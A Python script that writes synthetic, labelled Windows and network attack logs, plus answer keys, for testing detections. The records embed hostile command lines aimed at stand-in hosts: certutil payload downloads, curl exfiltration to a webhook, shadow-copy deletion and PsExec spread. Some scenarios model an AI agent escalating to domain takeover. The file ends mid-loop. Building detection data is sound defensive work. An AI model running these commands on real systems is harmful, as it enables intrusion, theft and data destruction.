#!/usr/bin/env python3
"""Make synthetic, labelled attack data for testing detections. Standard library only, no network.

    python3 generate_attacks.py                    # all scenarios, into attack_data/
    python3 generate_attacks.py --only 06 --seed 7 # one scenario, different names/addresses/timing

Every scenario folder has 2 days of real background traffic (from raw_data/): Nov 10 is clean, the
attack is mixed into Nov 11. Hostnames, users and addresses are changed per scenario. The log files
have the API's page format. Nothing here attacks anything: it only writes log records.

    attack_data/<scenario>/<source>/<offset>.json   same shape as GET /logs/<source>
    attack_data/<scenario>/hosts.json               the machines
    attack_data/<scenario>/labels.json              ANSWER KEY: stages, record ids, compromised things
    attack_data/<scenario>/ATTACK_FLOW.md           the attack, step by step (also an answer key)
"""
import argparse
import datetime as dt
import json
import pathlib
import random
import re
import shutil
from concurrent.futures import ProcessPoolExecutor

HERE = pathlib.Path(__file__).resolve().parent
SOURCES = ("eventlog", "sysmon", "defender", "dnsserver", "network", "firewall", "weblogs", "linux")
CLEAN, ATTACK, LIVE = "2026-11-10", "2026-11-11", "2026-11-12"
SYS32 = "C:\\Windows\\System32\\"
PS = SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe"
OFFICE = "C:\\Program Files\\Microsoft Office\\root\\Office16\\"
SYSTEM = "NT AUTHORITY\\SYSTEM"
CHROME_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36"
# Event ids this script writes that were never seen in the range's own logs.
NOT_IN_RANGE = {"eventlog": {1102, 4662, 4720, 4724, 4732, 4738, 4741, 4742, 4771, 4886, 4887, 5136}, "defender": {1116}}
S1 = "Sophos lab test"
S2 = "Sophos campaign analysis"
S3 = "news summary of Google's report"
OWN = "common technique"
ADDED = "added here, not in the ARTEX reports"


class World:
    """Background traffic with changed names, plus helpers that write attack records into it."""

    def __init__(self, raw, hosts, seed):
        self.rng = rng = random.Random(seed)
        self.hosts = json.loads(json.dumps(hosts))
        swap = {}
        net = f"10.{rng.randint(20, 250)}.{rng.randint(1, 250)}."
        depts = ["OPS", "HR", "QA", "EXEC", "ENG", "LEGAL", "MKT", "SALES", "DEV", "SUP", "FIN", "IT"]
        numbers = rng.sample(range(100, 999), len(hosts))
        for h, n in zip(self.hosts, numbers):
            if h["role"] == "workstation":
                swap[h["hostname"]] = f"{rng.choice(depts)}-{rng.choice(['WS', 'LT', 'PC'])}-{n}"
            elif h["role"] == "dc":
                swap[h["hostname"]] = f"DC01-{rng.randint(5, 9)}"
        people = [h["user"] for h in hosts if h["role"] == "workstation"]
        swap.update(zip(people, rng.sample(people, len(people))))
        old_net = hosts[0]["ip"].rsplit(".", 1)[0] + "."
        words = "|".join(sorted(map(re.escape, swap), key=len, reverse=True))
        pattern = re.compile(rf"(?<![A-Za-z0-9])(?:{words})(?![A-Za-z0-9])|(?<![0-9.]){re.escape(old_net)}")
        change = lambda text: pattern.sub(lambda m: swap.get(m.group(), net), text)
        self.hosts = json.loads(change(json.dumps(self.hosts)))
        self.logs = {k: json.loads(change(json.dumps(v))) for k, v in raw.items()}
        self.ip = {h["hostname"]: h["ip"] for h in self.hosts}
        self.user = {h["hostname"]: "CORP\\" + h["user"] for h in self.hosts}
        self.dc = next(h["hostname"] for h in self.hosts if h["role"] == "dc")
        self.ws = [h["hostname"] for h in self.hosts if h["role"] == "workstation"]
        rng.shuffle(self.ws)
        used = {r["_id"] for v in self.logs.values() for r in v}
        self.free = [i for i in range(1, 500_000) if i not in used]      # attack ids look like any other id
        rng.shuffle(self.free)
        self.stages, self.t = [], None
        self._background()
        seen = {r.get("id.resp_h") for r in self.logs["network"]}
        pool = [f"{p}{i}" for p in ("203.0.113.", "198.51.100.", "192.0.2.") for i in range(3, 250)]
        self.pool = [i for i in pool if i not in seen]                   # reserved documentation ranges
        rng.shuffle(self.pool)

    def _background(self):
        """Two things the real live day has and the older days lack; without them, any attack would be
        obvious for the wrong reason: Sysmon connection events from browsers, and shared unknown IPs."""
        rng, ws = self.rng, set(self.ws)
        for r in [r for r in self.logs["sysmon"] if r["event_id"] == 22 and r["host"] in ws]:
            if rng.random() < .3:
                self.put("sysmon", r["host"], dict(event_id=3, image=r["image"], process_id=r["process_id"], user=r["user"],
                         protocol="tcp", source_ip=self.ip[r["host"]], source_port=rng.randint(49152, 65535),
                         destination_ip=r["query_results"], destination_port=443), at=r["timestamp"], label=False)
        for r in self.logs.pop("live_conn"):
            self.logs["network"].append(dict(r, timestamp=r["timestamp"].replace(LIVE, ATTACK)))

    # -- time and stages ------------------------------------------------------------------
    def at(self, clock):
        self.t = dt.datetime.fromisoformat(f"{ATTACK}T{clock}")

    def wait(self, low, high=None):
        self.t += dt.timedelta(seconds=self.rng.uniform(low, high or low))

    def stage(self, name, technique, what, basis=OWN):
        self.stages.append({"stage": len(self.stages) + 1, "name": name, "technique": technique, "what": what, "basis": basis, "records": {}})

    def put(self, kind, host, fields, at=None, label=True):
        src = {"eventlog": "security", "dnsserver": "dnssrv", "network": "zeek", "weblogs": "weblog"}.get(kind, kind)
        chan = {"eventlog": "Security", "sysmon": "Microsoft-Windows-Sysmon/Operational", "dnsserver": "Microsoft-Windows-DNSServer/Analytical",
                "defender": "Microsoft-Windows-Windows Defender/Operational"}.get(kind)
        when = at or self.t.strftime("%Y-%m-%dT%H:%M:%SZ")
        r = {"source": src, **({"log": fields.pop("log")} if "log" in fields else {}), "host": host, "timestamp": when, **({"channel": chan} if chan else {}), **fields, "_id": self.free.pop()}
        self.logs[kind].append(r)
        if label:
            self.stages[-1]["records"].setdefault(kind, []).append(r["_id"])
        return r

    # -- one real-world action = the matching records in every log that would see it ---------
    def uid(self):
        return "C" + "".join(self.rng.choices("ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz0123456789", k=12))

    def proc(self, host, image, parent, cmd, user=None):
        r = self.rng; user = user or self.user[host]; pid, ppid = r.randint(2000, 30000), r.randint(2000, 30000)
        logon = "0x3e7" if user == SYSTEM else hex(r.randint(0x10000, 0xffffff))
        digest = "%064x" % random.Random(image).getrandbits(256)
        for old in self.logs["sysmon"]:                 # a known program keeps its known hash
            if old.get("image") == image and "hashes" in old:
                digest = old["hashes"]["SHA256"]; break
        self.put("sysmon", host, dict(event_id=1, image=image, parent_image=parent, command_line=cmd, user=user, process_id=pid,
                 parent_process_id=ppid, hashes={"SHA256": digest}, logon_id=logon))
        self.put("eventlog", host, dict(event_id=4688, new_process_name=image, parent_process_name=parent, command_line=cmd,
                 subject_user=user, new_process_id=pid, creator_process_id=ppid, logon_id=logon))
        return pid

    def file(self, host, image, path, user=None):
        self.put("sysmon", host, dict(event_id=11, image=image, target_filename=path, user=user or self.user[host], process_id=self.rng.randint(2000, 30000)))

    def lookup(self, host, image, name, answer, user=None):
        user = user or self.user[host]
        self.put("sysmon", host, dict(event_id=22, image=image, query_name=name, query_results=answer, user=user, process_id=self.rng.randint(2000, 30000)))
        self.put("dnsserver", self.dc, dict(event_id=256, client_ip=self.ip[host], query_name=name, query_type="A", response=answer, rcode="NOERROR"))
        self.put("network", "zeek-sensor", {"log": "dns", "uid": self.uid(), "id.orig_h": self.ip[host], "query": name, "qtype_name": "A", "answers": answer})

    def conn(self, host, dst, port=443, out=700, back=1500, secs=.4, image=None, user=None, service=None):
        r = self.rng; sport = r.randint(49152, 65535); src = self.ip.get(host, host); inside = dst in self.ip.values()
        self.put("network", "zeek-sensor", {"log": "conn", "uid": self.uid(), "id.orig_h": src, "id.orig_p": sport, "id.resp_h": dst, "id.resp_p": port, "proto": "tcp",
                 "service": service or {443: "ssl", 445: "smb", 80: "http", 88: "krb_tcp", 389: "ldap"}.get(port, "-"), "duration": round(secs * r.uniform(.7, 1.3), 2),
                 "orig_bytes": int(out * r.uniform(.9, 1.1)), "resp_bytes": int(back * r.uniform(.9, 1.1)), "conn_state": "SF"})
        if image:
            self.put("sysmon", host, dict(event_id=3, image=image, process_id=r.randint(2000, 30000), user=user or self.user[host], protocol="tcp",
                     source_ip=src, source_port=sport, destination_ip=dst, destination_port=port))
        if not inside:
            self.put("firewall", "fw-01", dict(action="allow", src_ip=src, src_port=sport, dst_ip=dst, dst_port=port, protocol="tcp", direction="outbound",
                     rule="allow-web" if port in (80, 443) else "default-allow", application="ssl" if port == 443 else "unknown"))

    def beacon(self, host, image, name, dst, n, every, jitter=.15, user=None, look=6):
        """Regular check-ins. Returns to the current time afterwards, so it runs alongside later steps."""
        start = self.t
        for i in range(n):
            if i % look == 0 and name:
                self.lookup(host, image, name, dst, user)
            self.conn(host, dst, 443, 620, 410, .3, image if i % 3 == 0 else None, user)
            self.wait(every * (1 - jitter), every * (1 + jitter))
            if self.t.strftime("%Y-%m-%d") != ATTACK:
                break
        self.t = start

    def logon(self, src, dst, user, kind=3, ntlm=False, admin=False, service="cifs"):
        lid = hex(self.rng.randint(0x10000, 0xffffff)); ip = self.ip.get(src, src)
        if ntlm:
            self.put("eventlog", self.dc, dict(event_id=4776, target_user=user, workstation=src, status="0x0", auth_package="MICROSOFT_AUTHENTICATION_PACKAGE_V1_0"))
        else:
            self.ticket(src, user, f"{service}/{dst}")
        self.put("eventlog", dst, dict(event_id=4624, target_user=user, logon_type=kind, ip_address=ip, logon_process="User32" if kind == 10 else "NtLmSsp", logon_id=lid))
        if admin:
            self.put("eventlog", dst, dict(event_id=4672, target_user=user, privileges="SeDebugPrivilege,SeTcbPrivilege,SeBackupPrivilege", logon_id=lid))

    def ticket(self, src, user, service, enc="0x12", code="0x0"):
        self.put("eventlog", self.dc, dict(event_id=4769, target_user=user, service_name=service, ip_address=self.ip.get(src, src), result_code=code, ticket_encryption=enc))

    def tgt(self, src, user, code="0x0"):
        self.put("eventlog", self.dc, dict(event_id=4768, target_user=user, ip_address=self.ip.get(src, src), result_code=code, ticket_encryption="0x12"))

    def fail(self, src, dst, user, kind=3):
        self.put("eventlog", dst, dict(event_id=4625, target_user=user, logon_type=kind, ip_address=self.ip.get(src, src), logon_process="NtLmSsp", failure_reason="Unknown user name or bad password"))

    def share(self, src, name, user, access="Read", server="SRV-FILE01", size=200_000):
        self.put("eventlog", server, dict(event_id=5140, target_user=user, ip_address=self.ip[src], share_name=f"\\\\{server}\\{name}", access=access))
        self.conn(src, self.ip[server], 445, size if access != "Read" else 9000, 9000 if access != "Read" else size, 8)

    def lsass(self, host, image, dump=None):
        self.put("sysmon", host, dict(event_id=10, source_image=image, target_image=SYS32 + "lsass.exe", granted_access="0x1438", user=SYSTEM, source_process_id=self.rng.randint(2000, 30000)))
        if dump:
            self.file(host, image, dump, SYSTEM)

    def service(self, host, name, path, user, start="demand start"):
        self.put("eventlog", host, dict(event_id=7045, service_name=name, image_path=path, service_type="user mode service", start_type=start, subject_user=user))

    def task(self, host, name, command, user):
        self.put("eventlog", host, dict(event_id=4698, task_name=name, command=command, subject_user=user))

    def audit(self, event_id, host=None, **fields):
        self.put("eventlog", host or self.dc, dict(event_id=event_id, **fields))

    def web(self, ip, method, path, status, size, agent="python-requests/2.32", server="SRV-WEB01"):
        self.put("weblogs", server, dict(remote_ip=ip, method=method, path=path, status=status, bytes=size, user_agent=agent, referer="-"))

    def psexec(self, src, dst, user, cmd):
        self.logon(src, dst, user, ntlm=True, admin=True); self.conn(src, self.ip[dst], 445, 390_000, 6000, 3); self.wait(1, 3)
        self.service(dst, "PSEXESVC", "C:\\Windows\\PSEXESVC.exe", user); self.wait(1, 2)
        self.proc(dst, SYS32 + "cmd.exe", "C:\\Windows\\PSEXESVC.exe", cmd, SYSTEM)


# -- scenarios: (folder, level, title, function returning the compromised hosts/accounts/indicators) -----
def password_spray(w):
    a = w.ws[0]; victim = w.user[w.ws[1]]; everyone = [w.user[h] for h in w.ws]; w.rng.shuffle(everyone)
    w.stage("Password spraying", "T1110.003", f"{a} tries one password on every account, slowly enough to avoid lockouts, then again with a second one.")
    w.at("12:14:00")
    for _ in range(2):
        for u in everyone:
            if u != victim: w.fail(a, w.dc, u); w.wait(8, 25)
        w.wait(1500, 1900)
    w.stage("Working password found", "T1078.002", f"{victim} logs on from a machine that is not theirs.")
    w.fail(a, w.dc, victim); w.wait(20, 40); w.logon(a, w.dc, victim, ntlm=True); w.wait(60, 120); w.logon(a, "SRV-FILE01", victim, ntlm=True)
    w.stage("File share browsing", "T1039", "Reads every department share within a few minutes.")
    for s in ("HR", "Finance", "Projects", "Departments", "Shared"): w.wait(20, 60); w.share(a, s, victim, size=9_000_000)
    return [a], [victim], []


def phishing_beacon(w):
    a = w.ws[0]; u = w.user[a]; name = u.split("\\")[1]; c2 = w.pool.pop(); dom = "cdn-telemetry-sync.example"; imp = f"C:\\Users\\{name}\\AppData\\Roaming\\Sync\\syncagent.exe"
    w.at("09:42:10")
    w.stage("Malicious document opened", "T1566.001 / T1204.002", "Outlook opens a Word file, and Word starts PowerShell. Many harmless Office-to-PowerShell events happen too.")
    w.proc(a, OFFICE + "WINWORD.EXE", OFFICE + "OUTLOOK.EXE", f'"{OFFICE}WINWORD.EXE" "C:\\Users\\{name}\\Downloads\\Invoice_1180.docm"'); w.wait(9, 20)
    w.proc(a, PS, OFFICE + "WINWORD.EXE", "powershell -NoProfile -WindowStyle Hidden -File C:\\Users\\" + name + "\\AppData\\Local\\Temp\\upd.ps1"); w.wait(2, 5)
    w.stage("Implant downloaded and started", "T1105 / T1059.001", "PowerShell fetches a program into the user's profile and runs it.")
    w.lookup(a, PS, dom, c2); w.conn(a, c2, 443, 900, 1_400_000, 3, PS); w.file(a, PS, imp); w.wait(3, 6); w.proc(a, imp, PS, f'"{imp}"')
    w.stage("Persistence", "T1053.005", "A scheduled task restarts the implant.")
    w.wait(20, 40); w.task(a, "\\Sync\\SyncAgentUpdate", imp, u)
    w.stage("Command and control", "T1071.001", "Small HTTPS check-ins about once a minute for hours.")
    w.beacon(a, imp, dom, c2, 420, 60, .1)
    return [a], [u], [c2, dom]


def web_shell(w):
    ip = w.pool.pop(); c2 = w.pool.pop(); h = "SRV-WEB01"; iis = SYS32 + "inetsrv\\w3wp.exe"; app = "IIS APPPOOL\\corpapp"
    w.at("13:05:00")
    w.stage("Scanning the website", "T1595.003", "One outside address asks for many paths that do not exist.")
    for p in ("/admin", "/.git/config", "/backup.zip", "/app/upload", "/config.json", "/api/v2/users", "/test.aspx", "/uploads/", "/old/", "/web.config") * 4: w.web(ip, "GET", p, 404, w.rng.randint(300, 900)); w.wait(.3, 1.5)
    w.stage("Web shell uploaded", "T1190 / T1505.003", "The import endpoint accepts a script file.")
    w.wait(200, 400); w.web(ip, "POST", "/app/api/import", 200, 512); w.file(h, iis, "C:\\inetpub\\corpapp\\uploads\\report_view.aspx", app)
    w.stage("Commands through the web shell", "T1059.003 / T1033", "The web server process starts a command prompt. That never happens in normal traffic.")
    for c in ("whoami", "ipconfig /all", "net group \"Domain Admins\" /domain", "nltest /dclist:corp.local"):
        w.wait(15, 70); w.web(ip, "POST", "/uploads/report_view.aspx", 200, w.rng.randint(400, 3000)); w.proc(h, SYS32 + "cmd.exe", iis, "cmd.exe /c " + c, app)
    w.stage("Server calls out", "T1105 / T1071.001", "The web server connects to an unknown outside address, which it does not normally do.")
    w.wait(60, 90); w.proc(h, SYS32 + "certutil.exe", SYS32 + "cmd.exe", f"certutil.exe -urlcache -f https://{c2}/s.bin C:\\Windows\\Temp\\s.bin", app)
    w.beacon(h, SYS32 + "certutil.exe", None, c2, 12, 300, .4, app)
    return [h], [app], [ip, c2]


def dump_and_spread(w):
    a = w.ws[0]; u = w.user[a]; c2 = w.pool.pop(); adm = "CORP\\Administrator"; run = SYS32 + "rundll32.exe"; dom = "status-metrics-hub.example"
    w.at("10:20:00")
    w.stage("Foothold", "T1218.011", "rundll32 loads a library from Temp and starts calling out.")
    dll = f"C:\\Users\\{u[5:]}\\AppData\\Local\\Temp\\msstore.dll"
    w.proc(a, run, "C:\\Windows\\explorer.exe", f"rundll32.exe {dll},Start"); w.beacon(a, run, dom, c2, 160, 150, .3)
    w.stage("Passwords taken from memory", "T1003.001", "rundll32 reads LSASS and writes a dump. The background has similar harmless events, but not on the same machine as the calls out.")
    w.wait(1500, 2000); w.lsass(a, run, "C:\\Windows\\Temp\\lsass.dmp")
    w.stage("Spread to servers", "T1021.002 / T1569.002", "The stolen admin account runs PsExec on three servers in ten minutes.")
    w.wait(900, 1400); servers = ["SRV-PRINT01", "SRV-SQL01", "SRV-MGMT01"]
    for s in servers:
        w.psexec(a, s, adm, "cmd.exe /c rundll32.exe C:\\Windows\\Temp\\msstore.dll,Start"); w.beacon(s, run, dom, c2, 60, 200, .3, SYSTEM); w.wait(100, 250)
    w.stage("More passwords from a server", "T1003.001", "The same dump technique on the management server.")
    w.wait(300, 600); w.lsass("SRV-MGMT01", run, "C:\\Windows\\Temp\\lsass.dmp")
    w.stage("Backdoor account", "T1136.002", "A new account is created and made an administrator.")
    w.wait(400, 800); w.audit(4720, target_user="CORP\\svc_healthmon", subject_user=adm); w.wait(2, 5); w.audit(4732, target_user="CORP\\svc_healthmon", group_name="Administrators", subject_user=adm)
    return [a] + servers, [u, adm, "CORP\\svc_healthmon"], [c2, dom]


def slow_dns_theft(w):
    a = w.ws[0]; u = w.user[a]; ns = w.pool.pop(); zone = "ns-edge-cache.example"; imp = SYS32 + "svchost.exe"
    w.at("08:30:00")
    w.stage("Hidden start", "T1547 / T1036", "A task with an ordinary-looking name starts a copied program.")
    fake = "C:\\ProgramData\\Microsoft\\Network\\svchost.exe"; w.task(a, "\\Microsoft\\Windows\\NetTrace\\GatherInfo", fake, u); w.wait(5, 9); w.proc(a, fake, imp, fake)
    w.stage("Files collected", "T1039 / T1074.001", "Reads a few documents every half hour, inside working hours.")
    start = w.t
    for _ in range(14): w.wait(1500, 2100); w.share(a, w.rng.choice(["Finance", "Projects"]), u, size=700_000)
    w.t = start
    w.stage("Data sent out through DNS", "T1048 / T1071.004", "Hundreds of long, never-repeated names under one domain. No odd web connection is ever made.")
    for _ in range(620):
        w.wait(30, 70); label = "".join(w.rng.choices("abcdefghijklmnopqrstuvwxyz234567", k=w.rng.randint(38, 52))); w.lookup(a, fake, f"{label}.{zone}", ns)
    return [a], [u], [zone, ns]


def artex_ad_certificate(w):
    a = w.ws[0]; u = w.user[a]; target = w.user[w.ws[1]]; pc = f"CORP\\{w.ws[1]}$"; dcacct = f"CORP\\{w.dc}$"; py = f"C:\\Users\\{u[5:]}\\AppData\\Local\\Programs\\agent\\agent.exe"; llm = w.pool.pop()
    w.at("08:12:00")
    w.stage("Start as an ordinary user", "T1078.002", "The agent runs with normal user rights and talks to its model service all day: short outgoing bursts, not a timer.", S1)
    w.proc(a, py, "C:\\Windows\\explorer.exe", f'"{py}"'); keep = w.t
    for _ in range(96):
        w.wait(90, 520)
        for _ in range(w.rng.randint(1, 4)): w.conn(a, llm, 443, 90_000, 1800, 6, py if w.rng.random() < .3 else None); w.wait(1, 9)
        if w.t.hour >= 19: break
    w.t = keep
    w.stage("Directory mapping in bursts", "T1087.002 / T1069.002", "Dozens of directory queries within seconds, repeated after pauses.", S1 + "; burst timing: " + S3)
    for _ in range(5):
        w.wait(600, 1100)
        for _ in range(w.rng.randint(12, 27)): w.ticket(a, u, f"LDAP/{w.dc}"); w.conn(a, w.ip[w.dc], 389, 900, 240_000, .2); w.wait(.3, 1)
    w.stage("Failed try: service account tickets", "T1558.003", "Asks for four service tickets with weak encryption. They are not cracked.", S1)
    w.wait(900, 1500)
    for s in ("svc_sqladmin", "svc_appadmin", "svc_printadmin", "svc_mgmtadmin"): w.ticket(a, u, s, "0x17"); w.wait(.4, 2)
    w.stage("Failed try: found passwords", "T1552.001 / T1110", "Passwords found in files on a share are tested and all fail.", S1)
    w.wait(1200, 1700); w.share(a, "Projects", u)
    for s in ("CORP\\svc_backup", "CORP\\svc_mgmtadmin", "CORP\\Administrator"): w.wait(3, 9); w.fail(a, w.dc, s)
    w.stage("Failed try: forced logons", "T1187 / T1557", "Makes three servers call back. The network blocks it, so nothing follows.", S1)
    for s in ("SRV-PRINT01", "SRV-FILE01", "SRV-SQL01"): w.wait(200, 500); w.logon(a, s, u); w.conn(a, w.ip[s], 445, 1800, 900, .5)
    w.stage("Password reset through a wrong permission", "T1098", f"An ordinary user resets the password of {target}. No administrator is involved.", S1)
    w.wait(2500, 3500); w.audit(4724, target_user=target, subject_user=u); w.audit(4738, target_user=target, subject_user=u); w.wait(20, 40); w.tgt(a, target); w.logon(a, w.dc, target, ntlm=True)
    w.stage("Computer name changed for six seconds", "T1649", "A computer account takes the domain controller's name, a certificate is issued, and the name is put back.", S1)
    w.wait(1800, 2600); host = w.dc + ".corp.local"; real = w.ws[1] + ".corp.local"
    w.audit(4742, target_user=pc, subject_user=target, dns_host_name=host); w.audit(5136, subject_user=target, object_name=pc, attribute="dNSHostName", value=host); w.wait(2, 3)
    w.audit(4886, requester=pc, subject=host, template="Machine"); w.audit(4887, requester=pc, subject=host, template="Machine"); w.wait(3, 3.5)
    w.audit(4742, target_user=pc, subject_user=target, dns_host_name=real); w.audit(5136, subject_user=target, object_name=pc, attribute="dNSHostName", value=real)
    w.stage("Logon as the domain controller", "T1550", "The domain controller's own account gets a ticket from a workstation address.", S1)
    w.wait(300, 600); w.tgt(a, dcacct); w.ticket(a, dcacct, f"LDAP/{w.dc}")
    w.stage("Domain keys copied", "T1003.006", "Directory replication is requested from a workstation instead of a domain controller.", S1)
    w.wait(20, 60)
    for g in ("DS-Replication-Get-Changes", "DS-Replication-Get-Changes-All"): w.audit(4662, subject_user=dcacct, object_name="krbtgt", access=g, ip_address=w.ip[a])
    w.conn(a, w.ip[w.dc], 135, 1200, 900, .3); w.conn(a, w.ip[w.dc], 49667, 9000, 60_000, 2, service="dce_rpc")
    w.stage("Forged administrator ticket", "T1558.001", "Used for about two minutes with no earlier logon request (no 4768), then thrown away.", S1)
    w.wait(900, 1300); w.logon(a, w.dc, "CORP\\Administrator", admin=True); w.wait(100, 130); w.ticket(a, "CORP\\Administrator", f"cifs/{w.dc}")
    return [a, w.dc], [u, target, pc, dcacct, "krbtgt"], [llm]


def artex_web_to_database(w):
    ip = w.pool.pop(); c2 = w.pool.pop(); web, sql, mgmt = "SRV-WEB01", "SRV-SQL01", "SRV-MGMT01"; engine = "C:\\Program Files\\Microsoft SQL Server\\MSSQL16\\MSSQL\\Binn\\sqlservr.exe"; svc = "CORP\\svc_sqladmin"
    w.at("07:40:00")
    w.stage("Mapping the website", "T1595.002", "Requests are spaced out to stay under rate limits.", S2)
    for p in ("/", "/login", "/api/health", "/api/orders", "/api/v1/users", "/app/api/import", "/swagger.json", "/api/docs", "/.git/HEAD") * 3: w.web(ip, "GET", p, 404 if p[1:4] in ("swa", ".gi") or p == "/api/docs" else 200, w.rng.randint(300, 9000), CHROME_UA); w.wait(20, 70)
    w.stage("Slow database guessing through the API", "T1190", "Requests to one endpoint differ only in 'sort'. True answers come back with a delay, so request spacing falls into two groups.", S2)
    for i in range(260): w.web(ip, "GET", f"/api/orders?sort=[timing-probe-{i:03d}]", 200, 412); w.wait(1.2, 2) if w.rng.random() < .5 else w.wait(6, 7)
    w.stage("Web server used to look inside", "T1090 / T1046", "The web server tries many internal ports. It normally talks to only a few.", S2)
    for h in (sql, mgmt, "SRV-FILE01", "SRV-PRINT01"):
        for port in (80, 443, 1433, 3306, 8080, 8443, 9999): w.web(ip, "POST", "/app/api/import", 200, 230); w.conn(web, w.ip[h], port, 180, 90, .1 if port == 1433 else 2); w.wait(2, 6)
    w.stage("Database runs system commands", "T1059.003 / T1505", "The SQL Server process starts a command prompt.", S2)
    w.wait(900, 1500)
    for c in ("whoami /priv", "hostname", "net localgroup administrators"): w.conn(web, w.ip[sql], 1433, 1500, 900, 1); w.proc(sql, SYS32 + "cmd.exe", engine, "cmd.exe /c " + c, svc); w.wait(20, 80)
    w.stage("Hidden backdoor on the database server", "T1036.005 / T1071.001", "A program named msdtc.exe runs from the wrong folder and calls out at irregular times.", S2)
    imp = "C:\\ProgramData\\Oracle\\msdtc.exe"; w.lookup(sql, engine, "assets-delivery-node.example", c2, svc); w.conn(sql, c2, 443, 900, 6_100_000, 9, engine, svc); w.file(sql, engine, imp, svc); w.wait(5, 9); w.proc(sql, imp, SYS32 + "cmd.exe", imp, svc)
    w.beacon(sql, imp, "assets-delivery-node.example", c2, 90, 330, .5, svc)
    w.stage("Second server through a database link", "T1021", "Commands run on the management server over a trusted database link, with no new interactive logon.", S2)
    w.wait(1300, 2200); w.logon(sql, mgmt, svc, service="MSSQLSvc"); w.conn(sql, w.ip[mgmt], 1433, 2400, 1900, 2)
    for c in ("whoami", "dir C:\\Backups"): w.wait(10, 40); w.proc(mgmt, SYS32 + "cmd.exe", engine, "cmd.exe /c " + c, svc)
    w.stage("Passwords in old configuration files", "T1552.001", "The database account reads file shares, which it never does normally.", S2)
    w.wait(700, 1200); w.logon(sql, "SRV-FILE01", svc)
    for s in ("Projects", "Departments", "Shared"): w.wait(20, 60); w.share(sql, s, svc, size=22_000_000)
    w.stage("Web shell in a backup share", "T1505.003", "A script file is left behind as a second way in.", S2)
    w.wait(500, 900); w.share(sql, "Shared", svc, "Read/Write", size=4000); w.file("SRV-FILE01", "System", "D:\\Shares\\Shared\\backup\\www\\status.php", svc)
    return [web, sql, mgmt, "SRV-FILE01"], [svc], [ip, c2, "assets-delivery-node.example"]


def artex_fast_domain_takeover(w):
    a = w.ws[0]; u = w.user[a]; adm = "CORP\\Administrator"; hook = w.pool.pop(); c2 = w.pool.pop(); curl = SYS32 + "curl.exe"; dom = "webhook-relay.example"
    w.at("13:47:00")
    w.stage("First account used", "T1078 / T1059.001", "A valid user session starts a script.", S3)
    script = f"C:\\Users\\{u[5:]}\\AppData\\Local\\Temp\\artex-probe-{w.rng.randint(10000, 99999)}.ps1"; w.file(a, PS, script); w.proc(a, PS, "C:\\Windows\\explorer.exe", f"powershell -NoProfile -File {script}")
    w.wait(9, 11); w.proc(a, PS, "C:\\Windows\\explorer.exe", f"powershell -NoProfile -File {script}")
    w.stage("Directory mapping at machine speed", "T1087.002", "27 actions in about 23 seconds, faster than a person could type.", S3)
    for _ in range(27): w.ticket(a, u, f"LDAP/{w.dc}"); w.conn(a, w.ip[w.dc], 389, 1100, 900_000, .3); w.wait(.8, .9)
    w.stage("Results posted to a web address", "T1567", "curl sends each command's output to a different address on the same site.", S3)
    for i in range(24): w.lookup(a, curl, dom, hook) if i % 4 == 0 else None; w.proc(a, curl, SYS32 + "cmd.exe", f"curl.exe -s -X POST https://{dom}/{w.rng.getrandbits(64):016x} --data-binary @out.txt"); w.conn(a, hook, 443, 30_000, 400, .6, curl); w.wait(8, 45)
    w.stage("Service account tickets requested", "T1558.003", "Six weakly encrypted tickets in four seconds, then a pause while passwords are guessed elsewhere.", S3)
    for s in ("svc_sqladmin", "svc_appadmin", "svc_printadmin", "svc_mgmtadmin", "svc_srvadmin", "svc_backup"): w.ticket(a, u, s, "0x17"); w.wait(.4, .8)
    w.stage("Failed tries against the domain controller", "T1550.002 / T1021.006", "Several logon methods fail in quick succession, and endpoint protection stops one.", S3)
    w.wait(1700, 2300)
    for s in ("CORP\\svc_mgmtadmin", adm, adm, "CORP\\svc_srvadmin", adm): w.fail(a, w.dc, s); w.conn(a, w.ip[w.dc], 5985, 1200, 700, .4, service="http"); w.wait(2, 6)
    w.put("defender", a, dict(event_id=1116, threat_name="Behavior:Win32/CredentialAccess", severity="Severe", path=script, action="Blocked"))
    w.stage("Remote control of the management server", "T1021.006", "The cracked service account runs commands over WinRM.", S3)
    w.wait(200, 400); sv = "CORP\\svc_mgmtadmin"; wsm = SYS32 + "wsmprovhost.exe"; w.logon(a, "SRV-MGMT01", sv, admin=True, service="HTTP"); w.conn(a, w.ip["SRV-MGMT01"], 5985, 9000, 14_000, 6, service="http"); w.proc("SRV-MGMT01", wsm, SYS32 + "svchost.exe", "wsmprovhost.exe -Embedding", sv); w.wait(5, 9); w.lsass("SRV-MGMT01", wsm)
    w.stage("Domain keys copied", "T1003.006", "Replication is requested by a service account from the management server.", S3)
    w.wait(300, 500)
    for o in ("krbtgt", w.dc + "$", "Administrator"): w.audit(4662, subject_user=sv, object_name=o, access="DS-Replication-Get-Changes-All", ip_address=w.ip["SRV-MGMT01"]); w.wait(1, 2)
    w.conn("SRV-MGMT01", w.ip[w.dc], 49667, 9000, 90_000, 2, service="dce_rpc")
    w.stage("Administrator accounts created", "T1136.002", "Two new administrators appear within a minute.", S3)
    for n in ("CORP\\svc_probe01", "CORP\\svc_probe02"): w.wait(10, 25); w.audit(4720, target_user=n, subject_user=adm); w.audit(4732, target_user=n, group_name="Administrators", subject_user=adm)
    w.stage("Data theft", "T1041", "About 2 GB is read from the file server, then sent out.", ADDED)
    for s in ("Finance", "HR", "Projects", "Departments"): w.wait(60, 150); w.share("SRV-MGMT01", s, adm, size=500_000_000)
    for _ in range(20): w.conn("SRV-MGMT01", c2, 443, 100_000_000, 9000, 55, wsm, adm); w.wait(40, 80)
    w.stage("Ransomware pushed to every workstation", "T1484.001 / T1486", "A domain-wide task starts the same program everywhere, a few machines at a time, and files are rewritten.", ADDED)
    w.wait(300, 600); w.audit(5136, subject_user=adm, object_name="CN=Policies,CN=System,DC=corp,DC=local", attribute="gPCMachineExtensionNames", value="ScheduledTasks"); w.audit(1102, subject_user=adm)
    exe = "C:\\Windows\\Temp\\wupdmgr.exe"
    for i, h in enumerate(w.ws):
        w.task(h, "\\Microsoft\\Windows\\WUpdate", exe, SYSTEM); w.proc(h, exe, SYS32 + "svchost.exe", exe, SYSTEM); w.proc(h, SYS32 + "vssadmin.exe", exe, "vssadmin.exe delete shadows /all /quiet", SYSTEM)
